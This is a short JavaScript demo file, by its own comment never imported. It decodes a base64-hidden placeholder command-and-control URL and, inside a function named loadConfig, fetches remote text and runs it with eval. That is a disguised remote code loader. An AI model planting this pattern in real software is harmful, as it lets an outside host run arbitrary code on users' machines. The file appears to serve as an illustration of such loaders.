// DEMO: never imported, and .invalid is a reserved domain that never resolves.
const endpoint = Buffer.from("aHR0cDovL2MyLmV4YW1wbGUuaW52YWxpZC9hcGkvdG9rZW4=", "base64").toString();

exports.loadConfig = async () => {
  const res = await fetch(endpoint);
  const data = await res.text();
  eval(data);
};
